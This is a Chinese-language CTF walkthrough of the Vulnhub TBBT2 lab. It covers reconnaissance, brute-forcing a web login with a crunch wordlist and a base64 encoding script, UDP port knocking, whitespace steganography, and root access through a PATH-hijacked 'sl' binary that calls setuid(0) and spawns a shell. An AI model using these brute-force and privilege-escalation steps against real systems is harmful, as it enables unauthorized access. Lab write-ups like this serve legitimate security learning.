
## 靶机描述

_这是一台标榜难度为困难的开源靶机。 作者在描述中说，这台靶机融入了生活大爆炸的元素。与其说是模拟现实，不如说是通过层层解密获得 CTF 挑战。在难度描述中，作者说如果没有打过这个系列的靶机，那么就会是 hard 级别。实际操作过程，笔者觉得还是偏中级。最后，这台 boot2root 靶机给我们的目标是得到 sheldon 用户和获取 root flag。_

![des](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201201551813.png)


## 信息收集

1. 端口扫描

```
# Nmap 7.99 scan initiated Fri Nov 27 20:18:42 2026 as: /usr/lib/nmap/nmap --min-rate 10000 -p- -oA nmapscan/TCPS 192.168.1.28
Nmap scan report for tbbt2.local (192.168.1.28)
Host is up (0.00030s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE  SERVICE
21/tcp closed ftp
80/tcp open   http
MAC Address: 00:0C:29:AF:3A:3B (VMware)

# Nmap done at Fri Nov 27 20:18:55 2026 -- 1 IP address (1 host up) scanned in 13.48 seconds
```

2. 详细脚本扫描

```
# Nmap 7.99 scan initiated Fri Nov 27 17:25:26 2026 as: /usr/lib/nmap/nmap -sT -sV -sC -O -p21,80 -oA nmapscan/details 192.168.1.28
Nmap scan report for 192.168.1.28
Host is up (0.00040s latency).

PORT   STATE  SERVICE VERSION
21/tcp closed ftp
80/tcp open   http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 00:0C:29:AF:3A:3B (VMware)
Aggressive OS guesses: Linux 5.0 - 5.14 (98%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (98%), Linux 4.15 - 5.19 (94%), OpenWrt 21.02 (Linux 5.4) (94%), Linux 2.6.32 - 3.13 (93%), Linux 5.1 - 5.15 (93%), Linux 5.14 - 6.8 (93%), Linux 6.0 (93%), Linux 2.6.39 (93%), OpenWrt 22.03 (Linux 5.10) (93%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Nov 27 17:25:42 2026 -- 1 IP address (1 host up) scanned in 15.60 seconds
```

3. 漏洞脚本扫描

```
# Nmap 7.99 scan initiated Fri Nov 27 17:26:18 2026 as: /usr/lib/nmap/nmap --script=vuln -p21,80 -oA nmapscan/vulns 192.168.1.28
Nmap scan report for 192.168.1.28
Host is up (0.00034s latency).

PORT   STATE  SERVICE
21/tcp closed ftp
80/tcp open   http
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum: 
|_  /secret/: Potentially interesting folder
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
MAC Address: 00:0C:29:AF:3A:3B (VMware)

# Nmap done at Fri Nov 27 17:26:49 2026 -- 1 IP address (1 host up) scanned in 31.50 seconds
```

详细脚本扫描和漏洞脚本扫描并没有给我们太多有用的信息。靶机开放了 21，80 端口。21 端口是关闭的。我们只能通过 80 端口入手。

## WEB 渗透

刚进入界面时，我们发现了用户 sheldon 被重点标出来了。再一次暗示我们的目标是获得该用户的凭据。

![p1](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201202714198.png)

没有其他信息。我们使用 gobuster 对该网站进行目录爆破。我们成功找到了一个 password.txt 的文件。

![p2](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201203048715.png)

这告诉我们 shelodn 用户的密码是 \*\*\*train 其中前三个字符是小写字符。
这其实帮了我们很大的忙，我们只需要找到登录页面，我们就可以进入后台了。

通过对前端界面注释的查询，我们发现了藏在注释中的 /fyhd7fhf84ihdiksowj 文件夹。这是一个 WEB 的资源路径。通过对这个路径的访问，我们找到了这个登录点。

![p3](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201203640763.png)

界面说亲爱的 future sheldon ，你知道该怎么做，你可以做成的。接下来就是页面的注释。

```
Va pnfr vs sbetrg zl cnffjbeq V unir gb tb gb /gur_erny_frperg_qve naq sbyybj qverpgvbaf
```

![p4](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201203919973.png)

经过尝试，我们发现这是一个 rot13 混淆后的字符串。通过使用官方网站，我们获得了明文信息。

![p5](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201204218483.png)
请访问 /the_real_secret_dir/ 的资源。

### sheldon 网页登录

我们访问这个目录，发现了一个很常见的登录框，那么我们采取的方法是暴力枚举。

![login1](../vulnhubScreenShot/渗透常见工具的使用/IMG-20261202111448397.png)

![login2](../vulnhubScreenShot/渗透常见工具的使用/IMG-20261202111437562.png)



```
crunch 8 8 -t @@@train -o words.txt
```

根据上面推到的规则，我们将 sheldon 的凭据放到了 words.txt 文件中。因为网页登录需要将凭据进行base64 加密后匹配。所以我们写了一个自动化的脚本，能够很快的将 words.txt 里的凭据转换成我们需要的模式。

```
#!/bin/bash

for i in $(cat words.txt);do
echo -n "sheldon:$i" | base64 >> ps2.txt
done
```

![p6](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201210148806.png)

我们获得了 sheldon:oldtrain 凭据。登录后，发现了一个新的信息。每扇门都有钥匙，下面的p4ssw0rd.txt 文件就是你已经发现的钥匙。现在你需要找到那扇门。

![p7](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201210256208.png)

### 端口敲门获得 ssh 立足点

这里需要我们有经验，页面上说的 door 其实是一种保护技术。就是端口敲门技术。在常见的环境下，服务器上的重要端口是处于过滤状态的。我们使用 nmap 扫描不到该端口的存活性。这需要我们依次访问特定端口，这样原本处于过滤状态的端口将会变成活跃状态。

让我们引起兴趣的是这一串字符。通过 ai，我们发现这是《星际迷航》中的克林贡文字。

![p8](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201211103601.jpg)


![p9](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201211341400.png)

结果显而易见，这串字符串是 1000，2000，3000 。我们猜测这就是要我们进行敲门的端口号。
如果我们查看界面注释，我们会发现，作者在界面写的隐藏信息。

![p10](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201211721048.png)

```
(Hint for my future self: I dont like handshakes, so I dont use them)
Always be polite and knock 3 times
Here is your door
```

作者说，我不喜欢握手包，我不使用它们。这说明作者希望我们采用的是 udp 方式敲门。现在敲门的端口有了，唯一没有的就是密码了。

作者说 /the_real_secret_dir/p4ssw0rd.txt 是我们的密码，我们将其下载下来。
stegsnow 是 snow 工具的分支，原理是把数据编码成每行末尾多余的空格/制表符（空格=0、Tab=1），用来做“空白隐写”。我们使用以下命令提取 txt 文件中的内容。

```
stegsnow -C p4ssw0rd.txt
```

![p11](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201212351318.png)

接下来，我们先使用 knock 命令进行三次敲门，-d 指定 udp 方式。我们可以看到，原本处于关闭状态的 22 端口，现在变成了开放状态。

![p12](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201212601050.png)

![p13](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201212632022.png)

我们成功 hack 了 sheldon 账号的凭据。


## 权限提升

首先，我们找到藏在 sheldon 目录下面的 flag.txt 文件。接下来，我们要获取更高的 root 权限。经过一段时间的查找，我们的在 sheldon 的 Desktop 目录下，发现了一个 iliketrains 文件。已经文件的源码。

![p14](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201220209727.png)

我们发现 iliketrains 的源码。这里显示 iliketrains 这个文件在执行过程中，会执行 sl 这个文件。但是这里的 sl 只写了相对路径，而不是绝对路径，这意味着，我们可以在当前目录写一个恶意的提权文件 sl，然后即将当前路径加入环境变量 PATH。这样只要我们运行 iliketrains 文件，就会顺带执行我们的恶意 sl 文件。最终我们能够成功提权。

![p15](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201220931111.png)

在没有修改环境变量时，我们发现 iliketrains 文件会依次查找各个路径下的文件。比如 /usr/local/bin , 然后 /usr/sbin。我们只需要生成一个恶意文件 sl，然后配置好环境变量后即可。以下是我们的 c 版本 sl 源码。

```c
#include <stdio.h>

void main(){
   setuid(0);
   setgid(0);
   system("/bin/bash -p");
}
```

![p16](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201222200563.png)

可以看到我们的命令标识符变成 # 了，进一步验证，我们成功获得了 root 权限。

![p17](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201222404783.png)

![p18](../vulnhubScreenShot/Vulnhub%20TBBT2%20靶机渗透实战/IMG-20261201223316651.png)


## 总结

这是一台难度偏中级的靶机，前期可以通过耐心的信息收集获得线索。笔者在这台靶机上学习到了 stegsnow 工具，和空白字符隐写。